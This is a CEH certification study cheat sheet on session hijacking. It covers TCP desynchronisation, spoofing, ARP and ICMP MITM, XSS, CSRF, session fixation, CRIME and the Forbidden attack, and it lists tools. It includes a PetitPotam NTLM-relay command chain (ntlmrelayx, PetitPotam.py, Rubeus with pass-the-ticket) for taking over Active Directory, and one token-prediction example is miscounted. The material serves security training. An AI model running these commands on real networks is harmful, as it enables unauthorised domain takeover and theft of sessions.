# CEH Module 11 — Session Hijacking: Detailed Methodology Cheat Sheet

Source: Module 11_Session_Hijacking.pdf
Module: Session Hijacking (Module 11 of CEH v12/AI-enhanced edition)

---

## 1. SESSION HIJACKING CONCEPTS

### 1.1 What Is Session Hijacking
A web server sends a session identification token or key to a web client after successful authentication. These session tokens differentiate multiple sessions the server establishes with clients. Web servers use various mechanisms to generate random tokens and controls to secure the tokens during transmission.

**Session hijacking** = an attack in which an attacker takes over a valid Transmission Control Protocol (TCP) communication session between two computers. Because most authentication is performed only at the start of a TCP session, an attacker can gain access to a machine while a session is in progress. Attackers can sniff all traffic from established TCP sessions and perform identity theft, information theft, fraud, etc.

**How it works:**
- Attacker exploits session-token generation mechanism or token security controls to establish an unauthorized connection with a target server.
- Attacker guesses or steals a valid session ID (identifies authenticated users) and uses it to establish a session with the server.
- Web server responds to attacker's requests under the impression it is communicating with an authenticated user.
- Attackers can launch MITM and DoS attacks via session hijacking.

### 1.2 Why Session Hijacking Is Successful

| Factor | Description |
|--------|-------------|
| **Absence of account lockout for invalid session IDs** | Attacker can make several attempts with varying session IDs embedded in genuine URL until actual session ID determined (brute-force attack). No warning message displayed. |
| **Weak session-ID generation algorithm or small session IDs** | Linear algorithms using time/IP for session IDs are predictable. Short session IDs are easily determined. |
| **Insecure handling of session IDs** | Attacker retrieves stored session-ID info via DNS poisoning, XSS exploitation, browser bug exploitation. |
| **Indefinite session timeout** | "Remember me" option gives unlimited time to guess valid session ID. Attacker uses static session IDs after capturing cookie file; can break into proxy server logging/caching session IDs. |
| **Most TCP/IP computers are vulnerable** | Design flaws inherent in TCP/IP make all machines running TCP/IP vulnerable. |
| **Countermeasures don't work without encryption** | Easy to sniff session IDs in flat network if transport security not set up properly during session ID cookie transmission, even with SSL. |

### 1.3 Session Hijacking Process (3 Phases)

| Phase | Description |
|-------|-------------|
| **1. Tracking the connection** | Attacker uses network sniffer to track victim/host, or Nmap to scan network for target with predictable TCP sequence. Captures sequence and acknowledgment numbers (SEQ/ACK) because TCP checks these numbers. Uses these numbers to construct packets. |
| **2. Desynchronizing the connection** | Attacker changes SEQ/ACK numbers of server. Sends null data to server; server's SEQ/ACK advances while target doesn't register increment. Alternative: send reset flag (RST) to break connection early in setup. Attacker waits for SYN/ACK from server to host, then immediately sends RST + SYN with identical parameters (port number) but different sequence number. Server closes connection with target, initiates new one based on SYN with different sequence number on same port. Server sends SYN/ACK to target; attacker detects (doesn't intercept) and sends ACK to server. Server enters established state. Both server and target desynchronized but in established state. FIN flag approach reveals attack via ACK storm (endless loop of ACK packets). |
| **3. Injecting the attacker's packet** | Once connection between server and target is interrupted, attacker injects data into network or actively participates as MITM, passing data from target to server and vice-versa while reading and injecting data at will. |

### 1.4 Packet Analysis of a Local Session Hijack
Three activities:
1. **Tracking of a session** — Sniff network traffic to monitor/track session.
2. **Desynchronization of the session** — Easy if attacker knows next sequence number (NSN) used by client. Determine NSN by: (a) sniff traffic, find ACK packet, determine NSN based on ACK; or (b) transmit data with guessed sequence numbers (unreliable). If attacker can access network and sniff TCP session, can easily determine sequence number = "local session hijacking."
3. **Injection of commands during the session**

### 1.5 Types of Session Hijacking

| Type | Description |
|------|-------------|
| **Passive Session Hijacking** | After hijacking, attacker only observes and records all traffic during session. Uses sniffers to obtain user IDs and passwords. Later logs in as valid user. Password sniffing is simplest attack for raw network access. |
| **Active Session Hijacking** | Attacker takes over existing session by breaking connection on one side or actively participating. Example: MITM attack. Must guess sequence number before target responds to server. OS vendors use random initial sequence numbers, making prediction difficult on current networks. |

### 1.6 Session Hijacking in OSI Model

| Level | Description |
|-------|-------------|
| **Network-Level Hijacking** | Interception of packets during transmission between client and server in TCP/UDP session. Successful attack provides crucial info usable for application-level sessions. Attackers perform this because no per-web-application modification needed. Focuses on data flow of protocol shared across all web applications. |
| **Application-Level Hijacking** | Gaining control over HTTP user session by obtaining session IDs. Attacker gains control of existing session and creates new unauthorized sessions using stolen data. Both network-level and application-level often occur together. |

### 1.7 Spoofing vs. Hijacking

| Concept | Description |
|---------|-------------|
| **Blind hijacking** | Attacker predicts sequence numbers victim host sends to create connection appearing to originate from host (blind spoof). Relies on sequence-number prediction. Attacker cannot observe replies (no route back to attacker's IP, routers don't broadcast ARP across Internet). Must anticipate responses and prevent host from sending TCP/RST to victim. Predicts sequence numbers remote host expects from victim, then hijacks communication. Useful for exploiting trust relationships. |
| **Spoofing attack** | Attacker pretends to be another user/machine (victim) to gain access. Initiates new session using victim's stolen credentials instead of taking over existing active session. Simple IP spoofing easy to perform. Requires root access to create raw packets. To establish spoofed connection via session hijacking, attacker must know sequence numbers used by target machine; must forecast NSN. In blind hijacking, attacker cannot view response. IP spoofing without session hijack doesn't require guessing sequence number (no open session). Source routing allows attacker to specify route IP packet takes to destination; attacker performs source routing then sniffs traffic as it passes by. Session spoofing uses captured authentication credentials to establish session; active hijacking eclipses pre-existing session. |
| **Key difference** | Session hijacking = taking over existing active session (relies on legitimate user to connect and authenticate). IP spoofing = initiating new session with stolen credentials. |

**Requirements for successful non-encrypted TCP session hijacking:**
- Non-encrypted session-oriented traffic present
- Ability to recognize TCP sequence numbers from which NSN can be predicted
- Ability to spoof host's MAC or IP address to receive communications not destined for attacker's host
- If on local segment: sniff and predict ISN + 1; route traffic back by poisoning ARP caches on two legitimate hosts

---

## 2. APPLICATION-LEVEL SESSION HIJACKING

### 2.1 Overview
Attacker steals or predicts valid session token to gain unauthorized access to web server or create new unauthorized session. Network-level and application-level hijacking often occur together. Relies on HTTP sessions.

**Techniques to obtain valid session ID:** stealing, guessing, brute forcing.

### 2.2 Stealing Session IDs
- Physical access: acquire files containing session IDs or memory contents of user's system or server.
- Sniffing tools: Wireshark, Riverbed Packet Analyzer Plus — sniff traffic between client and server, extract session IDs from packets.
- Once session ID determined, attacker masquerades as victim and sends session ID to web server before victim does, taking control of existing legitimate session.

### 2.3 Guessing Session IDs
Attacker attempts to guess session IDs by observing session variables. Range of session ID values that can be guessed is limited. Effective only when servers use weak/flawed session-ID generation mechanisms.

### 2.4 Brute-Forcing Session IDs
Attacker generates and tests all possible permutations of session ID values until one works. DSL can generate up to 1,000 session IDs per second. Most useful when session ID algorithm is non-random. Also known as session prediction attack if predicted range is very small.

### 2.5 Ways a Session Token Can Be Compromised

| Method | Description |
|--------|-------------|
| Session sniffing | Sniff HTTP traffic to extract session IDs |
| Predictable session token | Guess/predict weak session IDs |
| MITM attack | Intercept and modify client-server communication |
| MITB attack | Trojan between browser and security mechanisms |
| XSS attack | Inject malicious client-side scripts |
| CSRF attack | Exploit victim's active session with trusted site |
| Session replay attack | Capture and replay authentication token |
| Session fixation attack | Force user's browser to use attacker-chosen session ID |
| CRIME attack | Exploit TLS/SSL/SPDY/HTTPS compression |
| Forbidden attack | Reuse cryptographic nonce in TLS handshake |
| Session donation attack | Donate attacker's session ID to target user |
| PetitPotam hijacking | Coerce DC authentication via MS-EFSRPC API |

### 2.6 Compromising Session IDs Using Sniffing
Web server identifies user's connection through unique session ID (session token). Server sends session token to client browser after successful authentication. Token comprises variable-width string used in HTTP request header (cookie), URL, or body.

**Steps:**
1. Attacker uses packet sniffing tools (Wireshark, Riverbed Packet Analyzer Plus) to intercept HTTP traffic between victim and web server.
2. Attacker analyzes captured packets to identify valuable info (session IDs, passwords).
3. Once session ID determined, attacker masquerades as victim and sends session ID to web server before victim does.
4. Attacker uses valid token session to gain unauthorized access; takes control over existing legitimate session.

### 2.7 Compromising Session IDs by Predicting Session Token
Session ID = proof of authenticated session. If attacker can guess/predict session ID, fraudulent activity possible. Session prediction bypasses authentication schema. Attackers predict session IDs generated by weak algorithms and impersonate website user.

**Steps:**
1. Attacker collects high number of simultaneous session IDs in same time window, keeping variable constant.
2. Collects valid session IDs useful for identifying authenticated users.
3. Studies session ID structure, info used to generate it, algorithm used by web application to secure it.
4. From findings, attacker predicts session ID.
5. Alternative: brute-force technique — generate and test different session ID values until access gained.

### 2.8 How to Predict a Session Token

**Analyzing Token Patterns:**
- **Sequential tokens:** Tokens issued sequentially (001, 002, 003). Attacker observes series, identifies pattern. If tokens increase by one, predicts next token by adding 1 to last observed token. Example: 1001, 1002, 1003 → next is 1003.
- **Timestamp-based tokens:** Tokens incorporating predictable elements (timestamps). If token includes timestamp, attacker guesses token based on current time. Example: user123-20240611T1234 includes timestamp 20240611T1234; attacker predicts next token if knows format and current date.

**Brute-Force Attacks:**
- **Small token space size:** If token space (number of possible tokens) is small, brute-force feasible. Example: tokens 0000–9999 limited to 10,000 values; attacker writes script to try all.
- **Lack of rate-limiting:** Without rate-limiting, attackers generate numerous tokens without being blocked. Example: 1,000 tokens per minute indefinitely.

**Weak Random Number Generators:**
- **Predictable PRNG:** PRNGs not truly random or poorly seeded produce predictable token sequences. If attacker determines seed or algorithm, predicts future tokens. Example: PRNG uses current time as seed; attacker knows this and replicates token generation.

**Attack Steps After Prediction:**
1. Attacker acquires current session ID and connects to web application.
2. Attacker implements brute-force technique or calculates next session ID.
3. Attacker modifies current value in cookie/URL/hidden form field and assumes next user's identity.

### 2.9 Compromising Session IDs Using MITM Attack
MITM = intrude into existing connection between systems, intercept messages. Attacker splits TCP connection into two: client-to-attacker and attacker-to-server. After intercepting TCP connection, attacker reads, modifies, inserts fraudulent data. For HTTP transaction, TCP connection between client and server is target.

### 2.10 Compromising Session IDs Using MITB Attack
MITB = similar to MITM but uses Trojan horse to intercept/manipulate calls between browser and security mechanisms/libraries. Attacker positions Trojan between browser and security mechanism; Trojan modifies web pages/transaction content or inserts additional transactions. Invisible to user and web application. Main objective: financial theft via Internet banking manipulation. Succeeds even with SSL, PKI, 2FA.

**Steps to Perform MITB Attack:**
1. Trojan infects computer's software (OS or application).
2. Trojan installs malicious code (extension files) and saves in browser configuration.
3. After user restarts browser, malicious code (extension files) loaded.
4. Extension files register handler for every webpage visit.
5. When page loaded, extension matches URL with list of known targeted sites.
6. User logs in securely to website.
7. Extension registers button event handler when specific page load detected with specific pattern, compares with targeted list.
8. When user clicks button, extension uses DOM interface, extracts all data from form fields, modifies values.
9. Browser sends form and modified values to server.
10. Server receives modified values, cannot distinguish original from modified.
11. After server performs transaction, receipt generated.
12. Browser receives receipt for modified transaction.
13. Browser displays receipt with original details.
14. User believes original transaction received by server without interception.

### 2.11 Compromising Session IDs Using Client-Side Attacks
Client-side attacks target vulnerabilities in client applications interacting with malicious server or processing malicious data. Attacker sends email with malicious link or tricks user into visiting malicious website. Vulnerable client-side apps: unprotected websites, Java Runtime Environment, browsers (major target). Occurs when clients connect to malicious servers and process harmful data.

**Client-side attacks to compromise session IDs:**
- **XSS:** Inject malicious client-side scripts into web pages viewed by other users.
- **Malicious JavaScript codes:** Embed script in web page that captures session tokens in background, sends to attacker.
- **Trojans:** Change proxy settings in user's browser to send all sessions through attacker's machine.

### 2.12 Cross-Site Script (XSS) Attack
XSS = client-side attack compromising session token via malicious code/programs. Occurs when dynamic web page receives malicious data from attacker and executes it on user's system. Dynamic pages don't control how clients read output. Attackers insert malicious JavaScript, VBScript, ActiveX, HTML, or Flash applet into vulnerable dynamic page. Page executes script on user's machine, collects personal info, steals cookies, redirects users, executes malicious code.

**Steps:**
1. User establishes valid session with server.
2. Attacker sends crafted link to victim with malicious JavaScript.
3. User clicks link; JavaScript runs automatically, performs attacker's instructions.
4. Result displays current session ID of user.
5. Attacker creates specific JavaScript code to fetch user's session ID.
6. Attacker uses stolen session ID to establish valid session with server.

### 2.13 Cross-Site Request Forgery (CSRF) Attack
CSRF = one-click attack or session riding. Attacker exploits victim's active session with trusted site to perform malicious activities (item purchases, modification/retrieval of account info). Attacker creates host form with malicious info, sends to authorized user. User fills form, sends to web server. Data originates from trusted user, server accepts. CSRF exploits trust website has on user's browser (unlike XSS which exploits user's trust in website).

**Steps:**
1. Attacker hosts web page with form appearing legitimate; page already contains attacker's request.
2. User, believing form original, enters login and password.
3. Once user completes form, page submitted to real site.
4. Real site's server accepts form, assuming sent by user based on authentication credentials.
5. Server accepts attacker's request.

### 2.14 Compromising Session IDs Using Session Replay Attacks
Attacker captures authentication token by listening to conversation between user and server. Once captured, replays authentication request to server with captured token, dodges server, gains unauthorized access.

**Steps:**
1. User establishes connection with web server.
2. Server asks user for authentication information as identity proof.
3. User sends authentication tokens to server; attacker captures token by eavesdropping on conversation.
4. Attacker replays request to server with captured authentication token and gains unauthorized access.

### 2.15 Compromising Session IDs Using Session Fixation
Session fixation = attacker fixes user's session ID in advance instead of server generating randomly at login. Attacker issues session ID to user's browser, forces it to use chosen session ID. Attack initiated before user logs in.

**Techniques:**
- Session token in URL argument
- Session token in hidden form field
- Session ID in a cookie

**Three phases:**
1. **Session set-up phase:** Attacker obtains legitimate session ID by establishing connection with target web server. If server supports idle session time-out, attacker sends requests repeatedly to keep trap session ID alive.
2. **Fixation phase:** Attacker introduces session ID to victim's browser, fixing the session.
3. **Entrance phase:** Attacker waits for victim to log in using trap session ID, then enters victim's session.

**Steps:**
1. Attacker establishes legitimate connection with target web server.
2. Target web server issues session ID (e.g., 0D6441FEA4496C2) to attacker.
3. Attacker sends link with established session ID (e.g., http://citibank.com/?SID=0D6441FEA4496C2) to victim, lures victim to click.
4. Victim clicks link, opens server's login page in browser for SID=0D6441FEA4496C2.
5. Web server checks session ID already established and active; doesn't create new session.
6. Victim enters login credentials; server grants access to bank account.
7. Attacker, knowing session ID, accesses victim's bank account via same URL.

### 2.16 Session Hijacking Using Proxy Servers
Attacker lures victim to click fake link appearing legitimate but redirects to attacker's server. Attacker forwards request to legitimate server on behalf of victim, serves as proxy for entire transaction. Acting as proxy, attacker captures session information during interaction between legitimate server and user.

### 2.17 Session Hijacking Using CRIME Attack
CRIME = Compression Ratio Info-Leak Made Easy. Client-side attack exploiting vulnerabilities in data-compression feature of protocols (SSL/TLS, SPDY, HTTPS). HTTPS compression mitigation low, making vulnerability dangerous.

**Steps:**
1. User logs into web application; authentication data stored in cookie.
2. Browser sends HTTPS request to web application; stored cookie used for authentication.
3. Cookies compressed using lossless data compression (DEFLATE), then encrypted. Difficult to obtain cookie value with simple sniffing.
4. Attacker uses social engineering to trick victim into clicking malicious link.
5. Malicious link injects code into victim's system or redirects to malicious website.
6. If victim already established HTTPS connection with secured web application, attacker sniffs victim's HTTPS traffic (e.g., ARP spoofing).
7. Attacker captures cookie value from HTTPS messages, sends multiple HTTPS requests to web application with cookie prepended with random characters.
8. Attacker monitors traffic between victim and web application to obtain compressed/encrypted cookie value.
9. Attacker analyzes cookie length and predicts actual authentication cookie value.
10. After obtaining cookie, attacker impersonates victim, hijacks session with secure web application, steals confidential info (passwords, SSN, credit card numbers).
11. Tool: CrimeCheck — detects whether web server has TLS or HTTP compression enabled (vulnerable to CRIME).

### 2.18 Session Hijacking Using Forbidden Attack
Forbidden attack = MITM attack executed when cryptographic nonce reused while establishing HTTPS session with server. TLS spec says nonces must be used once. Vulnerability: TLS implementation incorrectly reuses same nonce when data encrypted using AES-GCM during TLS handshake. Attacker generates cryptographic keys used for authentication. Repeating same nonce allows attacker to monitor and hijack connection. After hijacking HTTPS session and bypassing protection, attacker injects malicious code and forged content (JavaScript code or web fields prompting user to disclose passwords, SSN, confidential info).

**Steps:**
1. Attacker monitors connection between victim and web server, sniffs nonce from TLS handshake messages.
2. Attacker generates authentication keys using nonce and hijacks connection.
3. All traffic between victim and web server flows through attacker's machine.
4. Attacker injects JavaScript code or web fields into transmission towards victim.
5. Victim reveals sensitive info (bank account numbers, passwords, SSN) to attacker.

### 2.19 Session Hijacking Using Session Donation Attack
Session donation = attacker donates their own session ID to target user. Attacker first obtains valid session ID by logging into service, then feeds same session ID to target user. Session ID links target user to attacker's account page without disclosing info to victim. When victim clicks link and enters details (username, password, payment details), entered details linked to attacker's account. Attacker sends session ID via cross-site cooking, MITM attack, or session fixation.

**Steps:**
1. Attacker logs into service, establishes legitimate connection with target web server, deletes stored information.
2. Target web server issues session ID (e.g., 0D6441FEA4496C2) to attacker.
3. Attacker donates session ID (e.g., http://citibank.com/?SID=0D6441FEA4496C2) to victim, lures victim to click.
4. Victim clicks link, opens server's page in browser with SID=0D6441FEA4496C2; victim enters information and saves it.
5. Attacker logs in as themselves and acquires victim's information.

### 2.20 PetitPotam Hijacking
PetitPotam = domain controller (DC) forced by attacker to initiate authentication to attacker's server. Attacker uses Microsoft's Encrypting File System Remote Protocol (MS-EFSRPC) API call for authentication session hijacking. Attacker's SMB server manipulates session to make DC believe attacker is legitimate user to receive DC's NTLM hash. Requires attacker to possess valid credentials of legitimate user on network. Attacker relays NTLM authentication shared by DC to Active Directory Certificate Services (AD CS) and generates certificate. AD CS can play role of DC. Using certificate, attacker acquires administrative privileges, takes full control over AD server and entire network managed by DC.

**Steps to Perform PetitPotam Hijacking:**
1. Attacker uses already captured NTLM credentials to authenticate with target server.
2. Attacker uses EfsRpcOpenFileRaw command from MS-EFSRPC API to coerce target server to perform NTLM authentication of another system.
3. Attacker initiates NTLM replay attack to gain remote access to target AD CS.
4. Attacker creates AD certificate to gain administrator privileges to target AD server.

**Commands:**
```bash
# Identify the certificate authority
certutil.exe

# Set up HTTP/SMB configuration to capture credentials from DC (Impacket toolkit)
ntlmrelayx.py -t [URL of Certificate authority with web enrolment] -smb2support --adcs --template DomainController

# Force authentication using captured credentials through MS-EFSRPC API call
python3 PetitPotam.py -d [CA name] -u [Username] -p [Password] [Listener-IP] [IP of DC]

# Launch PetitPotam without credentials if DC is vulnerable (receive certificate's NTLM hashes)
python3 PetitPotam.py [Attacker's IP] [IP of DC]

# After obtaining NTLM hashes, invoke Rubeus to request Kerberos ticket for machine containing DC account privileges
Rubeus.exe asktgt /outfile.kirbi /dc:[DC-IP] /domain:[domain name] /user:[Domain username] /ptt /certificate:[NTLM hashes received from above command]
```

---

## 3. NETWORK-LEVEL SESSION HIJACKING

### 3.1 Overview
Attackers focus on network-level session hijacking because it doesn't require host access (unlike host-level) or per-application tailoring (unlike application-level). Network-level hijacking relies on hijacking transport and Internet protocols used by web applications in application layer. Attacker gathers critical info used to attack application-level sessions.

**Types:**
- Blind hijacking
- UDP hijacking
- TCP/IP hijacking
- RST hijacking
- MITM: packet sniffer
- IP spoofing: source routed packets

### 3.2 Three-Way Handshake
TCP uses three-way handshake to establish new connection.
1. Client-side connection in closed state; server-side in listening state.
2. Client initiates connection by sending ISN with SYN flag set. Client now in SYN-SENT state.
3. Server receives packet, acknowledges client sequence number, sends own ISN with SYN flag set. Server's state is SYN-RECEIVED.
4. Client acknowledges server sequence number by incrementing it and setting ACK flag. Client now in established state. Two machines established session and can communicate.
5. On receiving client's acknowledgement, server enters established state and sends acknowledgment, incrementing client's sequence number.
6. Connection closed via FIN or RST flag or timeout.
7. If RST flag set, receiving host enters CLOSED state, frees resources, drops additional incoming packets.
8. If FIN flag on, receiving host closes connection, enters CLOSE-WAIT state. Packets accepted if sequence number within range and follows predecessor.
9. If sequence number beyond acceptable range, packet dropped and ACK sent using expected sequence number.

**Required for communication:** IP address, port numbers, sequence numbers. IP address and port numbers easy to determine (available in IP packets, don't change). Sequence numbers change, so attacker must guess them for blind hijack.

**Example (Bob and server):**
1. Bob initiates connection with server, sends packet with SYN flag set.
2. Server receives packet, sends packet with SYN + ACK flag and ISN for server.
3. Bob sets ACK flag acknowledging receipt, increments sequence number by 1.
4. Two machines successfully established session.
If attacker can anticipate next sequence number and ACK number Bob will send, attacker can spoof Bob's address and start communication with server.

### 3.3 TCP/IP Hijacking
Attacker intercepts established connection between two communicating parties using spoofed packets, pretends to be one of those parties. Uses spoofed packets to redirect TCP traffic to attacker's machine. Victim's connection hangs; attacker communicates with host's machine on behalf of victim. Both victim and attacker must be on same network. Target server and victim machines can be located anywhere. Effective against systems using one-time passwords.

**Steps:**
1. Attacker sniffs victim's connection, uses victim's IP address to send spoofed packet with predicted sequence number.
2. Receiver processes spoofed packet, increments sequence number, sends acknowledgement to victim's IP address.
3. Victim machine unaware of spoofed packet; ignores receiver's ACK packet, turns off sequence number count.
4. Receiver receives packets with incorrect sequence number.
5. Attacker forces victim's connection with receiver machine into desynchronized state.
6. Attacker tracks sequence numbers and continuously spoofs packets originating from victim's IP address.
7. Attacker continues communicating with receiver machine while victim's connection hangs.

**Example:** Next expected sequence number is 1420. If attacker transmits that packet sequence number before user does, attacker desynchronizes connection between user and server. Server synchronizes with attacker; establishes connection between attacker and server. Server drops data sent by user with correct sequence number, believing it to be resent. User unaware, may resend data (no ACK received). Server drops all packets resent by user. Local session hijacking completed.

### 3.4 IP Spoofing: Source Routed Packets
Source routed packets useful for gaining unauthorized access to computer with trusted host's IP address. Attacker creates acceptable packets to insert into TCP session.

**Steps:**
1. Attacker spoofs trusted host's IP address so server managing session with host accepts packets from attacker.
2. Packets are source routed; sender specifies path from source to destination IP.
3. Source-routing technique fools server into believing it is communicating with user.
4. After spoofing IP address successfully, hijacker alters sequence and acknowledgment numbers.
5. Once numbers changed, attacker injects forged packets into TCP session before client can respond.
6. Leads to desynchronized state (sequence and ACK numbers not synchronized). Original packets lost; server receives packet with new ISN. Packets source routed to patched destination IP address specified by attacker.

### 3.5 RST Hijacking
RST hijacking = injecting authentic-looking reset (RST) packet using spoofed source IP address and predicting acknowledgment number. Hacker can reset victim's connection if uses accurate acknowledgment number. Victim believes source sent reset packet and resets connection. Performed using packet-crafting tools (Colasoft Packet Builder) and TCP/IP analysis tools (tcpdump).

### 3.6 Blind Hijacking
Attacker injects malicious data/commands into intercepted communications in TCP session even if victim disables source routing. Attacker must correctly guess next ISN of computer attempting to establish connection. Attacker can send malicious data/command (e.g., password setting to allow access from another location) but cannot view response. To view response, MITM is better option.

### 3.7 UDP Hijacking
UDP doesn't use packet sequencing or synchronizing. UDP session attacked more easily than TCP. UDP is connectionless; easy to modify data without victim noticing. In network-level session hijack, hijacker forges server reply to client UDP request before server can respond; attacker takes control of session. Server's reply can be restricted if sniffing used. MITM in UDP hijacking minimizes attacker's task (stops server's reply from reaching client).

**How UDP Hijacking Works:**
1. **Spoofing source IP address:** UDP doesn't require handshake before data transmission; attackers send UDP packets with spoofed source IP address (pretending to be another host).
2. **Intercepting the traffic:** Attacker sends forged UDP packets to client or server. Packets appear from legitimate source but contain malicious data/instructions.
3. **Manipulating the communication:** By inserting false information into data stream or initiating unauthorized requests, attacker manipulates behavior of application using UDP traffic.

### 3.8 MITM Attack Using Forged ICMP and ARP Spoofing
MITM uses packet sniffer to intercept communication between client and server. Attacker changes default gateway of client's machine, attempts to reroute packets. Packets between client and server routed through hijacker's host using:

| Technique | Description |
|-----------|-------------|
| **Forged ICMP** | ICMP sends error messages. Attacker forges ICMP packets to redirect traffic between client and host through hijacker's host. Hacker's packets send error messages indicating problems processing packets through original connection, fooling server and client into routing through hijacker's path. |
| **ARP Spoofing** | Hosts use ARP tables to map IP addresses to MAC addresses. Attacker fools host by broadcasting ARP request and changing ARP tables via forged ARP replies. Attacker sends forged ARP replies updating ARP tables of host broadcasting ARP requests. Routes traffic to attacker's host instead of legitimate IP address. |

In both techniques, attacker routes packets in transit between client and server through their machine.

---

## 4. SESSION HIJACKING TOOLS

| Tool | Source | Description |
|------|--------|-------------|
| **Hetty** | https://github.com | HTTP toolkit for security research. Features: MITM HTTP proxy with logs and advanced search; HTTP client for manually creating/editing requests and replaying proxied requests; intercepting requests/responses for manual review (edit, send/receive, cancel). |
| **Caido** | https://caido.io | Web security auditing toolkit. Intercepts and views HTTP requests in real time while browsing. Customization and testing of requests against large wordlists; automatically modifies incoming requests using Regex rules; resends requests to manually test endpoints. |
| **bettercap** | https://www.bettercap.org | Portable framework in Go for reconnaissance and attacks on Wi-Fi, Bluetooth LE, wireless HID, IPv4/IPv6 networks. |
| **Burp Suite** | https://portswigger.net | Session hijacking tool |
| **OWASP ZAP** | https://www.zaproxy.org | Session hijacking tool |
| **WebSploit Framework** | https://sourceforge.net | Session hijacking tool |
| **sslstrip** | https://pypi.org | Session hijacking tool |
| **JHijack** | https://sourceforge.net | Session hijacking tool |

---

## 5. QUICK REFERENCE CHEAT SHEET — KEY COMMANDS & STEPS

### Session Hijacking Process (Network-Level)
```
Phase 1 - Tracking:
  - Sniff network traffic or use Nmap to find target with predictable TCP sequence
  - Capture SEQ/ACK numbers of victim

Phase 2 - Desynchronizing:
  - Send null data to server to advance server's SEQ/ACK without target registering it
  - OR: Send RST + SYN (identical port, different sequence number) to break server-side connection
  - Wait for SYN/ACK from server, send ACK to server → both desynchronized but established

Phase 3 - Injecting:
  - Inject data into network or act as MITM, passing data while reading/injecting at will
```

### Three-Way Handshake (TCP)
```
1. Client → Server: SYN (with ISN)
2. Server → Client: SYN + ACK (with server ISN)
3. Client → Server: ACK (incremented sequence number)
4. Connection established
```

### TCP/IP Hijacking Steps
```
1. Sniff victim's connection
2. Send spoofed packet from victim's IP with predicted sequence number
3. Receiver increments sequence, sends ACK to victim's IP
4. Victim ignores ACK, connection desynchronizes
5. Attacker continuously spoofs packets from victim's IP
6. Attacker communicates with receiver; victim's connection hangs
```

### RST Hijacking
```
- Inject forged RST packet with spoofed source IP and predicted ACK number
- Victim resets connection, believing source sent the reset
- Tools: Colasoft Packet Builder, tcpdump
```

### Blind Hijacking
```
- Guess next ISN of target computer
- Inject malicious data/commands (cannot view response)
- Use MITM if response viewing needed
```

### UDP Hijacking
```
1. Spoof source IP address (no handshake required)
2. Send forged UDP packets to client or server
3. Insert false information or initiate unauthorized requests
```

### MITM via ARP Spoofing / Forged ICMP
```
- Forge ARP replies to update victim's ARP table → traffic routes to attacker
- Forge ICMP error messages → redirect traffic through attacker's host
```

### Application-Level Session ID Attacks

**Session Sniffing:**
```
1. Use Wireshark or Riverbed Packet Analyzer Plus to sniff HTTP traffic
2. Extract session IDs from captured packets (cookies, URLs, form bodies)
3. Send stolen session ID to server before victim → hijack session
```

**Session Prediction (Brute Force):**
```
1. Collect session IDs in same time window
2. Study session ID structure and generation algorithm
3. If sequential: predict next = last + 1
4. If timestamp-based: predict using current time + known format
5. If small token space: brute-force all permutations (e.g., 0000-9999)
6. If weak PRNG: determine seed/algorithm, predict future tokens
7. Modify cookie/URL/hidden form field with predicted session ID
```

**Session Fixation:**
```
1. Attacker connects to target web server, obtains session ID (e.g., 0D6441FEA4496C2)
2. Send victim link: http://target.com/?SID=0D6441FEA4496C2
3. Victim logs in using trap session ID
4. Server accepts (session already active), doesn't create new session
5. Attacker accesses victim's account using known session ID
```

**Session Donation:**
```
1. Attacker logs into service, obtains session ID
2. Donate session ID to victim via link (cross-site cooking, MITM, or fixation)
3. Victim enters details on page with attacker's session ID
4. Details linked to attacker's account
5. Attacker logs in and acquires victim's information
```

**XSS Session Theft:**
```
1. Attacker sends crafted link with malicious JavaScript to victim
2. Victim clicks link; JavaScript executes, captures session ID
3. Attacker uses stolen session ID to establish valid session with server
```

**CSRF:**
```
1. Attacker hosts page with form containing attacker's request
2. User submits form to real site with authentication credentials
3. Server accepts request from trusted user
```

**Session Replay:**
```
1. Capture authentication token by eavesdropping on user-server conversation
2. Replay request to server with captured token
3. Gain unauthorized access
```

**CRIME Attack:**
```
1. Trick victim into clicking malicious link (social engineering)
2. Sniff victim's HTTPS traffic (e.g., ARP spoofing)
3. Capture cookie value from HTTPS messages
4. Send multiple HTTPS requests with cookie + random characters
5. Monitor traffic, analyze cookie length, predict actual cookie value
6. Impersonate victim, hijack session
Tool: CrimeCheck (detects TLS/HTTP compression vulnerability)
```

**Forbidden Attack:**
```
1. Sniff nonce from TLS handshake messages
2. Generate authentication keys using nonce, hijack connection
3. All traffic flows through attacker's machine
4. Inject JavaScript/web fields to prompt user for sensitive info
```

### PetitPotam Hijacking Commands
```bash
certutil.exe
ntlmrelayx.py -t [CA URL with web enrolment] -smb2support --adcs --template DomainController
python3 PetitPotam.py -d [CA name] -u [Username] -p [Password] [Listener-IP] [IP of DC]
python3 PetitPotam.py [Attacker's IP] [IP of DC]          # without credentials
Rubeus.exe asktgt /outfile.kirbi /dc:[DC-IP] /domain:[domain] /user:[user] /ptt /certificate:[NTLM hashes]
```

### Session Hijacking Tools Summary
| Tool | Purpose |
|------|---------|
| Hetty | MITM HTTP proxy, request/response interception and replay |
| Caido | Real-time HTTP request interception, Regex modification, endpoint testing |
| bettercap | Network reconnaissance and attacks (Wi-Fi, Bluetooth, IPv4/IPv6) |
| Burp Suite | Web application session interception and manipulation |
| OWASP ZAP | Web security auditing, session hijacking |
| WebSploit Framework | Session hijacking attacks |
| sslstrip | HTTPS stripping, session hijacking |
| JHijack | Session hijacking tool |

---

## 6. COMPLETE SESSION HIJACKING METHODOLOGY SUMMARY

| Phase | Technique | Tools | Key Steps/Commands |
|-------|-----------|-------|-------------------|
| **Recon/Tracking** | Network sniffing, Nmap scan | Wireshark, Riverbed Packet Analyzer Plus, Nmap | Capture SEQ/ACK numbers, find predictable TCP sequences |
| **Desynchronize** | Null data injection, RST+SYN | Packet crafting tools | Send null data to advance SEQ/ACK; send RST+SYN with different sequence |
| **Network-Level Hijack** | TCP/IP hijacking, RST hijacking, Blind hijacking, UDP hijacking, IP spoofing (source routing) | Colasoft Packet Builder, tcpdump | Spoof packets with predicted sequence; inject RST; forge UDP replies; source-routed packets |
| **MITM (Network)** | Forged ICMP, ARP spoofing | bettercap, arpspoof | Forge ARP replies; forge ICMP error messages; route traffic through attacker |
| **App-Level: Stealing** | Session sniffing | Wireshark, Riverbed Packet Analyzer Plus | Extract session IDs from cookies/URLs/form bodies |
| **App-Level: Prediction** | Sequential/timestamp tokens, brute-force, weak PRNG | Custom scripts | Predict next token = last+1; brute-force small token space; replicate PRNG seed |
| **App-Level: Session Fixation** | Trap session ID via URL/cookie/hidden form | Web links | Obtain session ID, send to victim, victim logs in, attacker uses known session ID |
